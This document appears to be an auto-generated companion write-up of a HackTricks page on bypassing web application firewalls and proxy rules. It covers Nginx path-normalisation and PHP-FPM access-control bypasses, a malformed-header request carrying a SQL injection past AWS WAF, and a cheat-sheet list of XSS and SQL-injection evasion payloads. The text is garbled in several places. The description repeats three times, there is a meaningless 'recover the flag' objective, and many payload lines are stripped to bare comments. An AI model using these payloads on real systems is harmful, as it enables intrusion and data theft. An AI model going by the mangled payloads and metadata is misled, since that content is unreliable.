# Proxy / WAF Protections Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AB51ACBE06A09DC8`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/proxy-waf-protections-bypass.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/proxy-waf-protections-bypass.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Techniques from this research. Nginx rule example: In order to prevent bypasses Nginx performs path normalization before checking it. However, if the backend server performs a different normalization (removing characters that nginx doesn't remove) it might be possible to bypass this defense.

## Concept

Techniques from this research. Nginx rule example: In order to prevent bypasses Nginx performs path normalization before checking it. However, if the backend server performs a different normalization (removing characters that nginx doesn't remove) it might be possible to bypass this defense.

## Objective

Reproduce the documented solution for Proxy / WAF Protections Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bypass Nginx ACL Rules with Pathname Manipulation
- PHP-FPM
- Malformed Header
- Regex Bypasses

## Tools

ffuf, burpsuite, file

## Phases

### exploitation: Bypass Nginx ACL Rules with Pathname Manipulation

Techniques from this research. Nginx rule example: In order to prevent bypasses Nginx performs path normalization before checking it. However, if the backend server performs a different normalization (removing characters that nginx doesn't remove) it might be possible to bypass this defense.

Documented artifact:
location = /admin {
    deny all;
}

location = /admin/ {
    deny all;
}

### analysis: **PHP-FPM**

Nginx FPM configuration: Nginx is configured to block access to /admin.php but it's possible to bypass this by accessing /admin.php/index.php.

Documented artifact:
location = /admin.php {
    deny all;
}

location ~ \.php$ {
    include snippets/fastcgi-php.conf;
    fastcgi_pass unix:/run/php/php8.1-fpm.sock;
}

### analysis: Malformed Header

This research mentions that it was possible to bypass AWS WAF rules applied over HTTP headers by sending a "malformed" header that wasn't properly parsed by AWS but it was by the backend server. For example, sending the following request with a SQL injection in the header X-Query: It was possible to bypass AWS WAF because it wouldn't understand that the next line is part of the value of the header while the NODEJS server did (this was fixed).

Documented artifact:
GET / HTTP/1.1\r\n
Host: target.com\r\n
X-Query: Value\r\n
\t' or '1'='1' -- \r\n
Connection: close\r\n
\r\n

### exploitation: Regex Bypasses

Different techniques can be used to bypass the regex filters on the firewalls. Examples include alternating case, adding line breaks, and encoding payloads. Resources for the various bypasses can be found at PayloadsAllTheThings and OWASP. The examples below were pulled from this article.

```bash
alert(XSS) #changing the case of the tag
alert(XSS) #prepending an additional "alert(XSS) // #removing the closing tag
alert`XSS` #using backticks instead of parenetheses
java%0ascript:alert(1) #using encoded newline characters
.classname{background-image:url("javascript:alert(XSS)");} #uncommon tags
 #bypass space filter by using / where a space is expected
xss #extra characters
Function("ale"+"rt(1)")(); #using uncommon functions besides alert, console.log, and prompt
javascript:74163166147401571561541571411447514115414516216450615176 #octal encoding
 #unicode encoding
/?id=1+un/**/ion+sel/**/ect+1,2,3-- #using comments in SQL query to break up statement
new Function`alt\`6\``; #using backticks instead of parentheses
data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMik+ #base64 encoding the javascript
%26%2397;lert(1) #using HTML encoding
 #Using Line Feed (LF) line breaks
 # use any chars that aren't letters, numbers, or encapsulation chars between event handler and equal sign (only works on Gecko engine)
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/proxy-waf-protections-bypass.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/proxy-waf-protections-bypass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
